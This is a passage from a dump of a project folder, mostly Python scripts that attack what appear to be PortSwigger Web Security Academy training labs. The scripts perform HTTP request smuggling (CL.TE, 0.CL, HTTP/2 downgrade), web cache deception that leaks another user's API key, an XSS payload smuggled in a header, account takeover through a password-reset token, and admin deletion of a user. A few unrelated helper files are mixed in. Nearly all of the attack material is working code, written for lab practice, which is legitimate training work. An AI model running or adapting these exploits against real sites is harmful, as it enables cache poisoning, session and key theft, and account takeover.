print("=== TE.CL ===")
test_tecl()
```

===== db_template.py =====
```
from google.cloud import firestore
import os

PROJECT_ID = "project-ae13e8cf-c398-4b90-af4"
db = firestore.Client(project=PROJECT_ID)

def save_idea(idea, verdict, confidence, verification, reason):
    doc_ref = db.collection("ideas").document(idea[:1500])
    doc_ref.set({
        "idea": idea,
        "verdict": verdict,
        "confidence": confidence,
        "verification": verification,
        "reason": reason,
        "timestamp": firestore.SERVER_TIMESTAMP
    })

def save_source(idea, source_text):
    doc_ref = db.collection("sources").document()
    doc_ref.set({
        "idea_preview": idea[:100],
        "full_text": source_text,
        "timestamp": firestore.SERVER_TIMESTAMP
    })

def check_killed(idea):
    docs = db.collection("ideas").where("idea", "==", idea).limit(1).stream()
    for doc in docs:
        return True
    return False

def get_idea(idea):
    """Added to prevent 'AttributeError' in consistency checks."""
    docs = db.collection("ideas").where("idea", "==", idea).limit(1).stream()
    for doc in docs:
        return doc.to_dict()
    return None

def get_all_ideas():
    docs = db.collection("ideas").order_by("timestamp", direction=firestore.Query.DESCENDING).stream()
    return [doc.to_dict() for doc in docs]

def get_worth_building():
    docs = db.collection("ideas").where("verdict", "==", "ACCEPT").stream()
    return len(list(docs))

def init_db():
    """Dummy function to prevent any remaining 'init_db' calls from crashing."""
    pass
```

===== deception2.py =====
```
import socket, ssl, time, re

LAB_HOST = "0a65004804aee6fd82987e54007f0003.web-security-academy.net"
SESSION = "r7Cg8sIRW0bYrGPSPm1JV4Kb1GhiMlnJ"
PATH = "/my-account/foo.js"

def send_raw(raw_bytes, timeout=6):
    ctx = ssl.create_default_context()
    sock = socket.create_connection((LAB_HOST, 443), timeout=10)
    s = ctx.wrap_socket(sock, server_hostname=LAB_HOST)
    s.sendall(raw_bytes)
    s.settimeout(timeout)
    data = b""
    try:
        while True:
            chunk = s.recv(65535)
            if not chunk:
                break
            data += chunk
    except socket.timeout:
        pass
    s.close()
    return data

def build_smuggle_clte():
    smuggled = (
        f"GET {PATH} HTTP/1.1\r\n"
        f"Host: {LAB_HOST}\r\n"
        f"Cookie: session={SESSION}\r\n"
        f"Content-Type: application/x-www-form-urlencoded\r\n"
        f"Content-Length: 10\r\n"
        f"\r\n"
        f"x=1"
    )
    body = "0\r\n\r\n" + smuggled
    req = (
        f"POST / HTTP/1.1\r\n"
        f"Host: {LAB_HOST}\r\n"
        f"Content-Type: application/x-www-form-urlencoded\r\n"
        f"Content-Length: {len(body)}\r\n"
        f"Transfer-Encoding: chunked\r\n"
        f"\r\n"
        f"{body}"
    )
    return req.encode()

def check_cached():
    req = (
        f"GET {PATH} HTTP/1.1\r\n"
        f"Host: {LAB_HOST}\r\n"
        f"Connection: close\r\n\r\n"
    ).encode()
    return send_raw(req)

print(">>> sending smuggle to poison cache with own account page...")
send_raw(build_smuggle_clte(), timeout=3)
time.sleep(1)

print(">>> fetching cached path (no cookie)...")
resp = check_cached()
status = resp.split(b"\r\n", 1)[0] if resp else b"(none)"
print(status)

m = re.search(rb"apikey[^<]*", resp, re.IGNORECASE)
if m:
    print("FOUND:", m.group(0))
else:
    print(resp.decode(errors="replace")[:800])
```

===== deception3.py =====
```
import socket, ssl, time, re

LAB_HOST = "0a65004804aee6fd82987e54007f0003.web-security-academy.net"

def send_raw(raw_bytes, timeout=6):
    ctx = ssl.create_default_context()
    sock = socket.create_connection((LAB_HOST, 443), timeout=10)
    s = ctx.wrap_socket(sock, server_hostname=LAB_HOST)
    s.sendall(raw_bytes)
    s.settimeout(timeout)
    data = b""
    try:
        while True:
            chunk = s.recv(65535)
            if not chunk:
                break
            data += chunk
    except socket.timeout:
        pass
    s.close()
    return data

def build_smuggle():
    smuggled = "GET /my-account HTTP/1.1\r\nX-Ignore: X"
    body = "0\r\n\r\n" + smuggled
    req = (
        f"POST / HTTP/1.1\r\n"
        f"Host: {LAB_HOST}\r\n"
        f"Content-Type: application/x-www-form-urlencoded\r\n"
        f"Content-Length: {len(body)}\r\n"
        f"Transfer-Encoding: chunked\r\n"
        f"\r\n"
        f"{body}"
    )
    return req.encode()

attempt = 0
while attempt < 100:
    attempt += 1
    resp = send_raw(build_smuggle(), timeout=4)
    status = resp.split(b"\r\n", 1)[0] if resp else b"(none)"
    has_key = b"Your API Key" in resp or b"apikey" in resp.lower()
    print(f"[{attempt}] {status} api_key_found={has_key}")
    if has_key:
        m = re.search(rb"Your API Key is:.*", resp)
        print(">>> LEAKED:", resp.decode(errors="replace")[:1000])
        break
    time.sleep(0.5)
```

===== deception4.py =====
```
import socket, ssl, time, re

LAB_HOST = "0a65004804aee6fd82987e54007f0003.web-security-academy.net"
STATIC_PATH = "/resources/js/tracking.js"

def send_raw(raw_bytes, timeout=4):
    ctx = ssl.create_default_context()
    sock = socket.create_connection((LAB_HOST, 443), timeout=10)
    s = ctx.wrap_socket(sock, server_hostname=LAB_HOST)
    s.sendall(raw_bytes)
    s.settimeout(timeout)
    data = b""
    try:
        while True:
            chunk = s.recv(65535)
            if not chunk:
                break
            data += chunk
    except socket.timeout:
        pass
    s.close()
    return data

def build_smuggle():
    smuggled = "GET /my-account HTTP/1.1\r\nX-Ignore: X"
    body = "0\r\n\r\n" + smuggled
    req = (
        f"POST / HTTP/1.1\r\n"
        f"Host: {LAB_HOST}\r\n"
        f"Content-Type: application/x-www-form-urlencoded\r\n"
        f"Content-Length: {len(body)}\r\n"
        f"Transfer-Encoding: chunked\r\n"
        f"\r\n"
        f"{body}"
    )
    return req.encode()

def check_static():
    req = (
        f"GET {STATIC_PATH} HTTP/1.1\r\n"
        f"Host: {LAB_HOST}\r\n"
        f"Connection: close\r\n\r\n"
    ).encode()
    return send_raw(req, timeout=4)

attempt = 0
while attempt < 150:
    attempt += 1
    send_raw(build_smuggle(), timeout=3)
    if attempt % 3 == 0:
        resp = check_static()
        has_key = b"apikey" in resp.lower() or b"Your API Key" in resp
        cache_line = b"(no x-cache)"
        for line in resp.split(b"\r\n"):
            if line.lower().startswith(b"x-cache"):
                cache_line = line
        print(f"[{attempt}] check static -> {cache_line} key_found={has_key}")
        if has_key:
            print(">>> LEAKED:", resp.decode(errors="replace")[:600])
            break
    time.sleep(0.4)
```

===== deception.py =====
```
import socket, ssl, time, re

LAB_HOST = "0a65004804aee6fd82987e54007f0003.web-security-academy.net"
SESSION = "r7Cg8sIRW0bYrGPSPm1JV4Kb1GhiMlnJ"
PATH = "/my-account/foo.js"

def send_raw(raw_bytes, timeout=6):
    ctx = ssl.create_default_context()
    sock = socket.create_connection((LAB_HOST, 443), timeout=10)
    s = ctx.wrap_socket(sock, server_hostname=LAB_HOST)
    s.sendall(raw_bytes)
    s.settimeout(timeout)
    data = b""
    try:
        while True:
            chunk = s.recv(65535)
            if not chunk:
                break
            data += chunk
    except socket.timeout:
        pass
    s.close()
    return data

def build_smuggle_clte():
    smuggled = (
        f"GET {PATH} HTTP/1.1\r\n"
        f"Host: {LAB_HOST}\r\n"
        f"Cookie: session={SESSION}\r\n"
        f"Content-Type: application/x-www-form-urlencoded\r\n"
        f"Content-Length: 5\r\n"
        f"\r\n"
        f"x=1\r\n"
    )
    outer_cl = 4
    req = (
        f"POST / HTTP/1.1\r\n"
        f"Host: {LAB_HOST}\r\n"
        f"Content-Type: application/x-www-form-urlencoded\r\n"
        f"Content-Length: {outer_cl}\r\n"
        f"Transfer-Encoding: chunked\r\n"
        f"\r\n"
        f"0\r\n\r\n"
        f"{smuggled}"
    )
    return req.encode()

def check_cached():
    req = (
        f"GET {PATH} HTTP/1.1\r\n"
        f"Host: {LAB_HOST}\r\n"
        f"Connection: close\r\n\r\n"
    ).encode()
    return send_raw(req)

print(">>> sending smuggle to poison cache with own account page...")
send_raw(build_smuggle_clte(), timeout=3)
time.sleep(1)

print(">>> fetching cached path (no cookie)...")
resp = check_cached()
status = resp.split(b"\r\n", 1)[0] if resp else b"(none)"
print(status)

m = re.search(rb"apikey[^<]*", resp, re.IGNORECASE)
if m:
    print("FOUND:", m.group(0))
else:
    print(resp.decode(errors="replace")[:800])
```

===== delete_carlos_lab5.py =====
```
import requests, re

HOST = "0a71007b0376858480b2f8b7009a00cb.web-security-academy.net"
BASE = f"https://{HOST}"
NEW_PASSWORD = "Peace12345!"

s = requests.Session()

def get_csrf(html):
    m = re.search(r'name="csrf" value="([^"]+)"', html)
    return m.group(1) if m else None

r = s.get(f"{BASE}/login", timeout=15)
csrf = get_csrf(r.text)
r = s.post(f"{BASE}/login", data={"csrf": csrf, "username": "carlos", "password": NEW_PASSWORD}, timeout=15)

r = s.get(f"{BASE}/admin/delete?username=carlos", timeout=15)
print("delete status:", r.status_code)

r = s.get(f"{BASE}/", timeout=15)
print("lab solved:", "is-notsolved" not in r.text)
```

===== delete_carlos_lab6.py =====
```
import requests, re

HOST = "0ae30038047f82ef8089ee34003000db.web-security-academy.net"
BASE = f"https://{HOST}"
USERNAME = "prazfjv0mq"
PASSWORD = "Peace12345!"

s = requests.Session()

def get_csrf(html):
    m = re.search(r'name="csrf" value="([^"]+)"', html)
    return m.group(1) if m else None

r = s.get(f"{BASE}/login", timeout=15)
csrf = get_csrf(r.text)
r = s.post(f"{BASE}/login", data={"csrf": csrf, "username": USERNAME, "password": PASSWORD}, timeout=15)

r = s.get(f"{BASE}/admin/delete?username=carlos", timeout=15)
print("delete status:", r.status_code)

r = s.get(f"{BASE}/", timeout=15)
print("lab solved:", "is-notsolved" not in r.text)
```

===== delete_carlos.py =====
```
import requests, re

HOST = "0a2d006003f0953781bf2f99007100ed.web-security-academy.net"
BASE = f"https://{HOST}"

s = requests.Session()

def get_csrf(html):
    m = re.search(r'name="csrf" value="([^"]+)"', html)
    return m.group(1) if m else None

r = s.get(f"{BASE}/login", timeout=15)
csrf = get_csrf(r.text)
r = s.post(f"{BASE}/login", data={"csrf": csrf, "username": "wiener", "password": "peter"}, timeout=15)

r = s.get(f"{BASE}/admin/delete?username=carlos", timeout=15)
print("delete status:", r.status_code)

r = s.get(f"{BASE}/", timeout=15)
print("lab solved:", "is-notsolved" not in r.text)
```

===== desync_0cl.py =====
```
import socket, ssl, threading, time

LAB_HOST = "0ab1007e0413bbe3815d2fb300130085.web-security-academy.net"

def send_raw(raw_bytes, timeout=6):
    ctx = ssl.create_default_context()
    sock = socket.create_connection((LAB_HOST, 443), timeout=10)
    s = ctx.wrap_socket(sock, server_hostname=LAB_HOST)
    s.sendall(raw_bytes)
    s.settimeout(timeout)
    data = b""
    try:
        while True:
            chunk = s.recv(65535)
            if not chunk:
                break
            data += chunk
    except socket.timeout:
        pass
    s.close()
    return data

host = LAB_HOST

CL0_chopped = "GET /?Whatever=Iwant HTTP/1.1\r\nContent-Length: 123\r\nX: Y\r\n"

CL0_revealed = (
    f"GET /resources/labheader/js/labHeader.js HTTP/1.1\r\n"
    f"Host: {host}\r\n"
    f"Connection: keep-alive\r\n\r\n"
)

smuggled = (
    f"GET /post?postId=2 HTTP/1.1\r\n"
    f"Host: {host}\r\n"
    f'User-Agent: POC"><script>alert()</script>"XXX\r\n'
    f"Content-Type: application/x-www-form-urlencoded\r\n"
    f"Content-Length: 25\r\n\r\n"
    f"x=y"
)

request_B = (CL0_chopped + CL0_revealed + smuggled).encode()

def build_early(cl_value):
    return (
        f"GET /resources/images/blog.svg HTTP/1.1\r\n"
        f"Host: {host}\r\n"
        f"Content-Type: application/x-www-form-urlencoded\r\n"
        f"Content-Length : {cl_value}\r\n\r\n"
    ).encode()

early_cl = len(CL0_chopped)

attempt = 0
hits = 0
while True:
    attempt += 1
    resultB = {}
    def workerB():
        resultB['data'] = send_raw(request_B)
    tB = threading.Thread(target=workerB)
    tB.start()
    time.sleep(0.03)
    dataA = send_raw(build_early(early_cl), timeout=3)
    tB.join(timeout=8)
    dataB = resultB.get('data', b"")
    status_b = dataB.split(b"\r\n", 1)[0] if dataB else b"(timeout/none)"
    is_hit = b"javascript" in dataB or b"labHeader" in dataB
    if is_hit:
        hits += 1
    print(f"[{attempt}] A_len={len(dataA)} B_status={status_b} B_len={len(dataB)} HIT={is_hit}")

    if attempt % 4 == 0:
        victim = send_raw((f"GET / HTTP/1.1\r\nHost: {host}\r\nUser-Agent: foo\r\n\r\n").encode(), timeout=4)
        if b"alert()" in victim:
            print("### BLEED CONFIRMED - alert() payload leaked into victim-style response ###")
            print("Check the real lab page now for the solved banner.")
            break
        else:
            print(f"    [victim check {attempt}] no bleed yet")

    if attempt >= 150:
        print("Stopping after 150 attempts. Adjust timing/offset if no hits seen.")
        break
    time.sleep(0.2)
```

===== diag2.py =====
```
import socket, ssl

HOST = "0adf00650463430a805817a4005700f7.web-security-academy.net"
PORT = 443

revealed = (
    "GET /resources/labheader/js/labHeader.js HTTP/1.1\r\n"
    f"Host: {HOST}\r\n"
    "Connection: keep-alive\r\n"
    "\r\n"
)
smuggled = (
    "GET /post?postId=2 HTTP/1.1\r\n"
    f"Host: {HOST}\r\n"
    "User-Agent: a\"/><script>alert(1)</script>\r\n"
    "Content-Type: application/x-www-form-urlencoded\r\n"
    "Content-Length: 3\r\n"
    "\r\n"
    "x=y"
)
tail_bytes = (revealed + smuggled).encode()
real_cl = len(tail_bytes)
chopped = (
    "GET /?Whatever=Iwant HTTP/1.1\r\n"
    f"Host: {HOST}\r\n"
    f"Content-Length: {real_cl}\r\n"
    "X: Y\r\n"
    "\r\n"
)
requestB = (chopped.encode() + tail_bytes)

for attempt in range(10):
    ctx = ssl.create_default_context()
    sock = socket.create_connection((HOST, PORT), timeout=10)
    s = ctx.wrap_socket(sock, server_hostname=HOST)
    s.sendall(requestB)
    s.settimeout(8)
    data = b""
    try:
        while True:
            chunk = s.recv(65535)
            if not chunk:
                break
            data += chunk
    except socket.timeout:
        pass
    s.close()
    text = data.decode(errors="replace")
    if "400 Bad Request" in text:
        print(f"=== Attempt {attempt}: GOT 400, full response below ===")
        print(text)
        print("=== end ===")
        break
    else:
        print(f"Attempt {attempt}: {text[:30].strip()}")
```

===== diag.py =====
```
import socket, ssl

HOST = "0adf00650463430a805817a4005700f7.web-security-academy.net"
PORT = 443

revealed = (
    "GET /resources/labheader/js/labHeader.js HTTP/1.1\r\n"
    f"Host: {HOST}\r\n"
    "Connection: keep-alive\r\n"
    "\r\n"
)
smuggled = (
    "GET /post?postId=2 HTTP/1.1\r\n"
    f"Host: {HOST}\r\n"
    "User-Agent: a\"/><script>alert(1)</script>\r\n"
    "Content-Type: application/x-www-form-urlencoded\r\n"
    "Content-Length: 3\r\n"
    "\r\n"
    "x=y"
)
tail_bytes = (revealed + smuggled).encode()
real_cl = len(tail_bytes)
chopped = (
    "GET /?Whatever=Iwant HTTP/1.1\r\n"
    f"Host: {HOST}\r\n"
    f"Content-Length: {real_cl}\r\n"
    "X: Y\r\n"
    "\r\n"
)
requestB = (chopped.encode() + tail_bytes)

ctx = ssl.create_default_context()
sock = socket.create_connection((HOST, PORT), timeout=10)
s = ctx.wrap_socket(sock, server_hostname=HOST)
s.sendall(requestB)
s.settimeout(8)
data = b""
try:
    while True:
        chunk = s.recv(65535)
        if not chunk:
            break
        data += chunk
except socket.timeout:
    pass
s.close()
print(data.decode(errors="replace"))
```

===== discover_remove.py =====
```
import requests
import re

LAB = "https://0a260074045b554d80b1e9d800d700d0.web-security-academy.net"
CREDS = {"username": "wiener", "password": "peter"}
JACKET_PRODUCT_ID = "1"

CSRF_RE = re.compile(r'name="csrf" value="([^"]+)"')

def get_csrf(session, path):
    r = session.get(f"{LAB}{path}", timeout=10)
    m = CSRF_RE.search(r.text)
    return (m.group(1) if m else None), r.text

session = requests.Session()
csrf, _ = get_csrf(session, "/login")
session.post(f"{LAB}/login", data={"csrf": csrf, "username": CREDS["username"], "password": CREDS["password"]}, timeout=10)

csrf, _ = get_csrf(session, f"/product?productId={JACKET_PRODUCT_ID}")
session.post(f"{LAB}/cart", data={"csrf": csrf, "productId": JACKET_PRODUCT_ID, "redir": "PRODUCT", "quantity": "1"}, timeout=10)

csrf, _ = get_csrf(session, "/cart")
session.post(f"{LAB}/cart/coupon", data={"csrf": csrf, "coupon": "PROMO20"}, timeout=10)

r = session.get(f"{LAB}/cart", timeout=10)
print("===== FULL CART PAGE AFTER APPLYING COUPON =====")
print(r.text)
print("===== END =====")
```

===== do_checkout.py =====
```
import requests, re

LAB = "https://0a72000803b605ef80aba3ee002b0069.web-security-academy.net"
USER, PASS = "wiener", "peter"
JACKET_ID = 1

def get_csrf(html):
    m = re.search(r'name="csrf" value="([^"]+)"', html)
    return m.group(1) if m else None

def get_total(html):
    m = re.search(r'Total:</th>\s*<th>\$?([\d.,]+)</th>', html)
    return m.group(1) if m else None

s = requests.Session()
s.headers.update({"User-Agent": "Mozilla/5.0"})

r = s.get(f"{LAB}/login", timeout=10)
csrf = get_csrf(r.text)
s.post(f"{LAB}/login", data={"csrf": csrf, "username": USER, "password": PASS}, timeout=10)

r = s.get(f"{LAB}/cart", timeout=10)
total = get_total(r.text)
print("Cart total in THIS session:", total)

if total is None or float(total.replace(",", "")) > 50.00:
    print("This session's cart isn't discounted — the race needs to be refired in this exact session before checkout.")
else:
    csrf = get_csrf(r.text)
    r = s.post(f"{LAB}/cart/checkout", data={"csrf": csrf}, timeout=10)
    print("Checkout status:", r.status_code)
    print(r.text[:1000])
```

===== dump_admin.py =====
```
import requests, re

HOST = "0a2d006003f0953781bf2f99007100ed.web-security-academy.net"
BASE = f"https://{HOST}"

s = requests.Session()

def get_csrf(html):
    m = re.search(r'name="csrf" value="([^"]+)"', html)
    return m.group(1) if m else None

r = s.get(f"{BASE}/login", timeout=15)
csrf = get_csrf(r.text)
r = s.post(f"{BASE}/login", data={"csrf": csrf, "username": "wiener", "password": "peter"}, timeout=15)

r = s.get(f"{BASE}/admin", timeout=15)
print("status:", r.status_code)
print(r.text)
```

===== dump_cart2.py =====
```
import requests, re

LAB = "https://0a72000803b605ef80aba3ee002b0069.web-security-academy.net"
USER, PASS = "wiener", "peter"
JACKET_ID = 1

def get_csrf(html):
    m = re.search(r'name="csrf" value="([^"]+)"', html)
    return m.group(1) if m else None

s = requests.Session()
s.headers.update({"User-Agent": "Mozilla/5.0"})
r = s.get(f"{LAB}/login", timeout=10)
csrf = get_csrf(r.text)
s.post(f"{LAB}/login", data={"csrf": csrf, "username": USER, "password": PASS}, timeout=10)

r = s.get(f"{LAB}/product?productId={JACKET_ID}", timeout=10)
csrf = get_csrf(r.text)
s.post(f"{LAB}/cart", data={"csrf": csrf, "productId": str(JACKET_ID), "redir": "PRODUCT", "quantity": "1"}, timeout=10)

r = s.get(f"{LAB}/cart", timeout=10)
m = re.search(r'(<section class="maincontainer">.*?</section>)', r.text, re.S)
print(m.group(1) if m else r.text)
```

===== dump_cart3.py =====
```
import requests, re

LAB = "https://0a72000803b605ef80aba3ee002b0069.web-security-academy.net"
USER, PASS = "wiener", "peter"
JACKET_ID = 1

def get_csrf(html):
    m = re.search(r'name="csrf" value="([^"]+)"', html)
    return m.group(1) if m else None

s = requests.Session()
s.headers.update({"User-Agent": "Mozilla/5.0"})
r = s.get(f"{LAB}/login", timeout=10)
csrf = get_csrf(r.text)
s.post(f"{LAB}/login", data={"csrf": csrf, "username": USER, "password": PASS}, timeout=10)

r = s.get(f"{LAB}/product?productId={JACKET_ID}", timeout=10)
csrf = get_csrf(r.text)
s.post(f"{LAB}/cart", data={"csrf": csrf, "productId": str(JACKET_ID), "redir": "PRODUCT", "quantity": "1"}, timeout=10)

r = s.get(f"{LAB}/cart", timeout=10)
print(r.text)
```

===== dump_cart.py =====
```
import requests, re
from urllib.parse import urlparse

LAB = "https://0a72000803b605ef80aba3ee002b0069.web-security-academy.net"
USER, PASS = "wiener", "peter"

def get_csrf(html):
    m = re.search(r'name="csrf" value="([^"]+)"', html)
    return m.group(1) if m else None

s = requests.Session()
s.headers.update({"User-Agent": "Mozilla/5.0"})
r = s.get(f"{LAB}/login", timeout=10)
csrf = get_csrf(r.text)
s.post(f"{LAB}/login", data={"csrf": csrf, "username": USER, "password": PASS}, timeout=10)

r = s.get(f"{LAB}/cart", timeout=10)
# print everything from the first <table up to </table>, raw, no filtering
m = re.search(r'(<table.*?</table>)', r.text, re.S)
print(m.group(1) if m else r.text)
```

===== find_xss_post.py =====
```
import urllib.request, ssl

LAB_HOST = "0ab1007e0413bbe3815d2fb300130085.web-security-academy.net"
ctx = ssl.create_default_context()

for pid in range(1, 8):
    req = urllib.request.Request(
        f"https://{LAB_HOST}/post?postId={pid}",
        headers={"User-Agent": "XSSPROBE123TEST"}
    )
    try:
        with urllib.request.urlopen(req, context=ctx, timeout=10) as resp:
            body = resp.read().decode(errors="replace")
        hit = "XSSPROBE123TEST" in body
        print(f"postId={pid} reflected={hit}")
    except Exception as e:
        print(f"postId={pid} error={e}")
```

===== finish_lab4.py =====
```
import requests, re

HOST = "0a2d006003f0953781bf2f99007100ed.web-security-academy.net"
BASE = f"https://{HOST}"
CONFIRM_LINK = "https://0a2d006003f0953781bf2f99007100ed.web-security-academy.net/confirm-email?user=wiener&token=Ww8fvPIVcscItPHU"

s = requests.Session()

def get_csrf(html):
    m = re.search(r'name="csrf" value="([^"]+)"', html)
    return m.group(1) if m else None

r = s.get(f"{BASE}/login", timeout=15)
csrf = get_csrf(r.text)
r = s.post(f"{BASE}/login", data={"csrf": csrf, "username": "wiener", "password": "peter"}, timeout=15)
print("login status:", r.status_code)

r = s.get(CONFIRM_LINK, timeout=15)
print("confirm status:", r.status_code)

r = s.get(f"{BASE}/my-account", timeout=15)
print("my-account shows carlos@ginandjuice.shop:", "carlos@ginandjuice.shop" in r.text)
print("my-account shows admin panel link:", "/admin" in r.text)

r = s.get(f"{BASE}/admin", timeout=15)
print("admin page status:", r.status_code)
admin_csrf = get_csrf(r.text)
print("admin csrf:", admin_csrf)

if admin_csrf:
    r = s.post(f"{BASE}/admin/delete", data={"csrf": admin_csrf, "username": "carlos"}, timeout=15)
    print("delete status:", r.status_code)

# check solved
r = s.get(f"{BASE}/", timeout=15)
print("lab solved:", "is-notsolved" not in r.text)
```

===== finish_lab5.py =====
```
import requests, re

HOST = "0a71007b0376858480b2f8b7009a00cb.web-security-academy.net"
BASE = f"https://{HOST}"
TOKEN = "27d2766a054c26774178a5ae96d7c6a0471f9dc6"
NEW_PASSWORD = "Peace12345!"

s = requests.Session()

def get_csrf(html):
    m = re.search(r'name="csrf" value="([^"]+)"', html)
    return m.group(1) if m else None

r = s.get(f"{BASE}/forgot-password?user=carlos&token={TOKEN}", timeout=15)
csrf = get_csrf(r.text)
print("reset form csrf:", csrf)

r = s.post(f"{BASE}/forgot-password", data={
    "csrf": csrf,
    "token": TOKEN,
    "user": "carlos",
    "new-password-1": NEW_PASSWORD,
    "new-password-2": NEW_PASSWORD,
}, timeout=15)
print("reset submit status:", r.status_code)
print(r.text[-1500:])

# now login as carlos
r = s.get(f"{BASE}/login", timeout=15)
csrf = get_csrf(r.text)
r = s.post(f"{BASE}/login", data={"csrf": csrf, "username": "carlos", "password": NEW_PASSWORD}, timeout=15)
print("login as carlos status:", r.status_code, r.url)

# admin delete
r = s.get(f"{BASE}/admin", timeout=15)
print("admin page status:", r.status_code)
print(r.text[-2500:])
```

===== finish_lab6.py =====
```
import requests, re

HOST = "0ae30038047f82ef8089ee34003000db.web-security-academy.net"
BASE = f"https://{HOST}"
USERNAME = "prazfjv0mq"
PASSWORD = "Peace12345!"

s = requests.Session()

def get_csrf(html):
    m = re.search(r'name="csrf" value="([^"]+)"', html)
    return m.group(1) if m else None

r = s.get(f"{BASE}/login", timeout=15)
csrf = get_csrf(r.text)
r = s.post(f"{BASE}/login", data={"csrf": csrf, "username": USERNAME, "password": PASSWORD}, timeout=15)
print("login status:", r.status_code, r.url)

r = s.get(f"{BASE}/admin", timeout=15)
print("admin page status:", r.status_code)
print(r.text[-2000:])
```

===== fswrite.py =====
```
import os, re
J = os.path.expanduser('~/sr3-launcher/app/src/main/java/com/sr3launcher')
F = os.path.join(J, 'Fs.java')
L = os.path.join(J, 'LauncherActivity.java')

new_write = r'''    private static volatile String lastWriteError = "";

    /** Why the last write failed (empty if it worked). */
    static String lastWriteError() { return lastWriteError; }

    private static String pipe(String cmd, byte[] data, int[] rc) throws Exception {
        Process p = spawn(new String[] {"sh", "-c", cmd});
        OutputStream o = p.getOutputStream();
        try { o.write(data); o.flush(); } catch (Exception ignored) { }
        try { o.close(); } catch (Exception ignored) { }
        String out = new String(drain(p.getInputStream()), "UTF-8").trim();
        rc[0] = p.waitFor();
        return out;
    }

    /**
     * Writes over the file in place; if the game's file refuses that (it was created with
     * owner-only permissions), writes a temp file next to it and renames it over the original.
     */
    static boolean write(String path, byte[] data) {
        lastWriteError = "";
        if (!ready()) { lastWriteError = "no access to the game files"; return false; }
        StringBuilder why = new StringBuilder();
        try {
            int[] rc = new int[1];
            String out = pipe("{ cat > " + q(path) + "; } 2>&1", data, rc);
            if (rc[0] == 0) return true;
            why.append("in place: ").append(out.length() == 0 ? "exit " + rc[0] : out).append("\n");
            String tmp = path + ".sr3tmp";
            out = pipe("{ cat > " + q(tmp) + " && chmod 660 " + q(tmp) + " && mv -f " + q(tmp) + " " + q(path)
                    + "; } 2>&1 || { rm -f " + q(tmp) + "; exit 1; }", data, rc);
            if (rc[0] != 0) {
                why.append("replace: ").append(out.length() == 0 ? "exit " + rc[0] : out);
                lastWriteError = why.toString().trim();
                return false;
            }
            String sz = shOut("stat -c %s " + q(path) + " 2>&1");
            if (!sz.equals(String.valueOf(data.length))) {
                why.append("replaced, but the file size is ").append(sz).append(" instead of ").append(data.length);
                lastWriteError = why.toString().trim();
                return false;
            }
            return true;
        } catch (Throwable t) {
            why.append(t.getMessage());
            lastWriteError = why.toString().trim();
            return false;
        }
    }
'''
s = open(F, encoding='utf-8').read()
pat = re.compile(r'    /\*\* [^\n]*\n    static boolean write\(String path, byte\[\] data\) \{.*?\n    \}\n', re.S)
assert len(pat.findall(s)) == 1, len(pat.findall(s))
s = pat.sub(lambda m: new_write, s, count=1)
open(F, 'w', encoding='utf-8').write(s)

t = open(L, encoding='utf-8').read()
old = 'say("Couldn\'t write the settings file.");'
n = t.count(old)
assert n >= 1, n
t = t.replace(old, 'say("Couldn\'t write the settings file.\\n" + Fs.lastWriteError());')
open(L, 'w', encoding='utf-8').write(t)
print('write fallback applied,', n, 'message(s) updated')
```

===== get_key.py =====
```
import socket, ssl, re

LAB_HOST = "0a65004804aee6fd82987e54007f0003.web-security-academy.net"
STATIC_PATH = "/resources/js/tracking.js"

ctx = ssl.create_default_context()
sock = socket.create_connection((LAB_HOST, 443), timeout=10)
s = ctx.wrap_socket(sock, server_hostname=LAB_HOST)
req = f"GET {STATIC_PATH} HTTP/1.1\r\nHost: {LAB_HOST}\r\nConnection: close\r\n\r\n".encode()
s.sendall(req)
s.settimeout(6)
data = b""
try:
    while True:
        chunk = s.recv(65535)
        if not chunk: break
        data += chunk
except socket.timeout:
    pass
s.close()

text = data.decode(errors="replace")
m = re.search(r"apikey.{0,80}", text, re.IGNORECASE)
print(m.group(0) if m else "not found in this fetch, try again")
print()
print(text)
```

===== h2cl.py =====
```
import socket, ssl, time, sys
from h2.connection import H2Connection
from h2.config import H2Configuration
from h2.events import DataReceived, StreamEnded, ResponseReceived

LAB_HOST = "0a6400c003abd6d080174eb1009d004e.web-security-academy.net"
EXPLOIT_HOST = "exploit-0abd00600394d659808e4d7d01d60089.exploit-server.net"

def send_poison(smuggled_host, path="/resources"):
    ctx = ssl.create_default_context()
    ctx.set_alpn_protocols(["h2"])
    sock = socket.create_connection((LAB_HOST, 443), timeout=10)
    s = ctx.wrap_socket(sock, server_hostname=LAB_HOST)

    config = H2Configuration(client_side=True, validate_outbound_headers=False, normalize_outbound_headers=False)
    conn = H2Connection(config=config)
    conn.initiate_connection()
    s.sendall(conn.data_to_send())

    smuggled = (
        f"GET {path} HTTP/1.1\r\n"
        f"Host: {smuggled_host}\r\n"
        f"Content-Length: 5\r\n"
        f"\r\n"
        f"x=1"
    ).encode()

    stream_id = conn.get_next_available_stream_id()
    headers = [
        (":method", "POST"),
        (":path", "/"),
        (":scheme", "https"),
        (":authority", LAB_HOST),
        ("content-length", "0"),
    ]
    conn.send_headers(stream_id, headers)
    conn.send_data(stream_id, smuggled, end_stream=True)
    s.sendall(conn.data_to_send())

    body = b""
    status = None
    s.settimeout(5)
    try:
        while True:
            data = s.recv(65535)
            if not data:
                break
            events = conn.receive_data(data)
            s.sendall(conn.data_to_send())
            for event in events:
                if isinstance(event, ResponseReceived):
                    for name, value in event.headers:
                        if name == b":status":
                            status = value.decode()
                if isinstance(event, DataReceived):
                    body += event.data
                if isinstance(event, StreamEnded):
                    s.close()
                    return status, body
    except socket.timeout:
        pass
    s.close()
    return status, body

mode = sys.argv[1] if len(sys.argv) > 1 else "confirm"

if mode == "confirm":
    print("Sending 6 poisons to confirm desync (expect mix of 200/404)...")
    for i in range(6):
        status, body = send_poison(LAB_HOST, "/resources")
        print(f"[{i}] status={status} len={len(body)}")
        time.sleep(0.5)

elif mode == "redirect-exploit":
    print("Poisoning with Host pointed at exploit server...")
    for i in range(6):
        status, body = send_poison(EXPLOIT_HOST, "/resources")
        print(f"[{i}] status={status} body-snippet={body[:200]}")
        time.sleep(0.5)

elif mode == "fire":
    print("Firing continuously every 1.5s, timed against victim's 10s cycle. Ctrl+C to stop.")
    i = 0
    while True:
        try:
            status, body = send_poison(EXPLOIT_HOST, "/resources")
            print(f"[{i}] status={status} len={len(body)}")
            i += 1
            time.sleep(1.5)
        except Exception as e:
            print(f"error: {e}, retrying...")
            time.sleep(1)
```

===== h2crlf.py =====
```
import socket, ssl, time, sys, re
from h2.connection import H2Connection
from h2.config import H2Configuration
from h2.events import DataReceived, StreamEnded, ResponseReceived

